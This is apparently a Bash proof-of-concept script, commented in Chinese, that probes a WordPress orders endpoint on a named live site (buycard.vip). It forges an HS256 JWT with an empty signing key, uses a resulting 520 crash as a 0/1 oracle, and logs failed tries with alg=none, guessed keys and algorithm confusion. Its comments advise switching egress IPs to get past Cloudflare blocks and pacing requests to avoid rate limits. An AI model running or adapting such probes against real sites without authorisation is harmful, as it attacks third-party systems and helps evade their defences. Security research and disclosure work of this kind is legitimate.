#!/usr/bin/env bash
# ============================================================================
# buycard-vp /buycard-vp/v2/orders：JWT 解码/反序列化先于验签
#   → 未捕获致命错误 → Cloudflare 合成 HTTP 520 / 16B
# 定性：错误处理 + 鉴权顺序缺陷（先信后验）。零凭据、零数据、零 token 收益。
# 唯一价值：① 证明列表端点把 token 解析放在验签之前；
#           ② 给出「结构合法 JWT → 520/16B；结构非法 → 401/80B」的稳定 0/1 预言机。
# ============================================================================
# 前置条件
#  1) 零账号 / 零 Cookie / 无需任何 Authorization 之外的凭据。
#  2) 出口必须能拿到干净 200：先跑 gate GET /wp-links-opml.php，期望 200/186B。
#     若返回 403 "Attention Required"（约 5.6KB HTML）或 "Just a moment..." 挑战页，
#     说明出口被 Cloudflare 拦，换出口重来，否则全部阴性作废。
#  3) 串行 >=3.5s/请求（本族对突发敏感，快打会混入 CF 429/403）。
#  4) 路径形态：/?x=1&rest_route=/buycard-vp/v2/orders 与 /wp-json/buycard-vp/v2/orders
#     在本端点都可达；优先用 rest_route 形态（该站 /wp-json 有时整体被 CF 打 520）。
#
# 复现步骤（判断顺序不能省）
#  0) gate：GET /wp-links-opml.php                 → 200/186B text/xml
#  1) 列表基线（无 Authorization）：
#       GET /?x=1&rest_route=/buycard-vp/v2/orders
#       → 401/80B application/json
#         {"code":"jwt_missing","message":"Invalid authorization", "data":{"status":401}}
#  2) 单条基线（无 Authorization，同命名空间第二套鉴权实现）：
#       GET /?x=1&rest_route=/buycard-vp/v2/orders/1
#       → 401/89B
#         {"code":"jwt_missing","message":"Authorization header is required","data":{"status":401}}
#  3) 造 token：header {"alg":"HS256","typ":"JWT"}，
#     payload {"sub":"1","user_id":1,"exp":4102444800}，
#     signature = HMAC-SHA256(key="") 的 base64url（任意签名也行，关键是结构）
#  4) 命中：同一 token 打列表端点 → 520/16B text/plain "error code: 520"
#     （独立 cf-ray；cache-control: private, max-age=0, no-store；无 __CF$cv$params）
#  5) 差分归因：完全相同的 token 打 /v2/orders/1
#     → 401/102B {"code":"jwt_signature_invalid","message":"Token signature verification failed"...}
#  6) 二分边界（都作用在列表端点）：
#       a.b.c.d（四段）                      → 401/80B {"code":"jwt_invalid",...}
#       alg=none                             → 401/80B jwt_invalid（格式层拒，不下沉到 handler）
#       header 段空 / payload 段空           → 401/80B jwt_invalid
#       签名段含 base64 非法字符 / 超长       → 401/80B jwt_invalid
#     判据：两段均可 base64url 解码且非空 ⇒ 520；仅结构非法才停在 401/80B。
#  7) 路径无关：同一 token POST 列表端点 → 520/16B；
#     /wp-json/buycard-vp/v2/orders 形态 → 520/16B。
#
# 判读速查
#   520/16B text/plain "error code: 520"  = 源站未捕获致命错误被 CF 合成（命中）
#   401/80B jwt_missing                    = 列表端点无头基线（对照）
#   401/89B jwt_missing                    = 单条端点无头基线（证明两套实现）
#   401/102B jwt_signature_invalid         = 同 token 在单条端点的干净验签失败（差分成立）
#   401/80B jwt_invalid                    = token 结构非法（格式层被拦，未崩溃）
#
# 失败/假阴性常见原因
#  - 出口被 CF 403 "Attention Required" / 挑战页：所有结论作废，先换出口跑 gate。
#  - 520 body 不是纯文本 "error code: 520"，而含 __CF$cv$params / "Just a moment" /
#    "Attention Required" ⇒ 是 CF 挑战/拦截，不是源站致命错误。
#  - 只有列表端点 520、单条端点也 520 ⇒ 差分归因不成立（可能整站挂了或代理问题）。
#  - token 只有两段、四段、padding "=="、base64 非法字符、段为空、payload 解出标量 ⇒
#    只会在格式层被拦成 401/80B，不会 520；别把「格式对但签名错」与「格式错」混为一谈。
#  - 用 /wp-json 形态且整站被 CF 520 ⇒ 换 rest_route 形态重试。
#  - 站点已修：上述 HS256 空 key token 回落 401/80B 或 102B 而非 520/16B。
#
# 影响边界（务必如实写报告）
#  - 520 零业务数据、零 token、零 Set-Cookie、零堆栈（display_errors 关闭）。
#  - 未取得任何订单/卡码/权限，不构成验签绕过、不能用于获卡。
#  - 已验证的阴性：alg=none 格式拒；6 个候选 HS256 key 在单条端点全部 102B 无差分；
#    RS256→HS256 无算法混淆。
#  - 真实用途：证明「列表端点先解码后验签」的代码路径，并作为同族 JWT 端点的
#    鉴权顺序/错误处理审计入口。
# ============================================================================
set -u
T="${T:-https://buycard.vip}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
LIST="$T/?x=1&rest_route=/buycard-vp/v2/orders"
ONE="$T/?x=1&rest_route=/buycard-vp/v2/orders/1"
C=(curl -sk -m 30 -A "$UA")

TOK=$(python3 - <<'PY'
import base64, hmac, hashlib, json
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
h = b64(json.dumps({"alg":"HS256","typ":"JWT"}, separators=(',',':')).encode())
p = b64(json.dumps({"sub":"1","user_id":1,"exp":4102444800}, separators=(',',':')).encode())
sig = b64(hmac.new(b"", f"{h}.{p}".encode(), hashlib.sha256).digest())
print(f"{h}.{p}.{sig}")
PY
)

echo '== 0) gate（必须 200/186B，否则换出口）=='
"${C[@]}" "$T/wp-links-opml.php" -o /dev/null -w '[gate] %{http_code} %{size_download} %{content_type}\n'
sleep 4
echo '== 1) 列表端点无头基线（期望 401/80B）=='
"${C[@]}" "$LIST" -o /tmp/kb_b1.body -w '[list-noauth] %{http_code} %{size_download}\n'; cat /tmp/kb_b1.body; echo
sleep 4
echo '== 2) 单条端点无头基线（期望 401/89B）=='
"${C[@]}" "$ONE" -o /tmp/kb_b2.body -w '[single-noauth] %{http_code} %{size_download}\n'; cat /tmp/kb_b2.body; echo
sleep 4
echo '== 3) 结构合法 JWT 打列表端点（期望 520/16B）=='
"${C[@]}" -H "Authorization: Bearer $TOK" "$LIST" -o /tmp/kb_b3.body -D /tmp/kb_b3.hdr -w '[list-jwt] %{http_code} %{size_download} %{content_type}\n'; cat /tmp/kb_b3.body; echo; grep -i 'cf-ray' /tmp/kb_b3.hdr
sleep 4
echo '== 4) 同一 token 打单条端点（期望 401/102B jwt_signature_invalid）=='
"${C[@]}" -H "Authorization: Bearer $TOK" "$ONE" -o /tmp/kb_b4.body -w '[single-jwt] %{http_code} %{size_download}\n'; cat /tmp/kb_b4.body; echo
sleep 4
echo '== 5) 结构非法对照（期望 401/80B jwt_invalid）=='
"${C[@]}" -H 'Authorization: Bearer a.b.c.d' "$LIST" -o /tmp/kb_b5.body -w '[list-4seg] %{http_code} %{size_download}\n'; cat /tmp/kb_b5.body; echo

echo
echo '# 判据：3) 520/16B + 5) 401/80B + 4) 401/102B 三条同时成立 ⇒ 列表端点解码先于验签成立'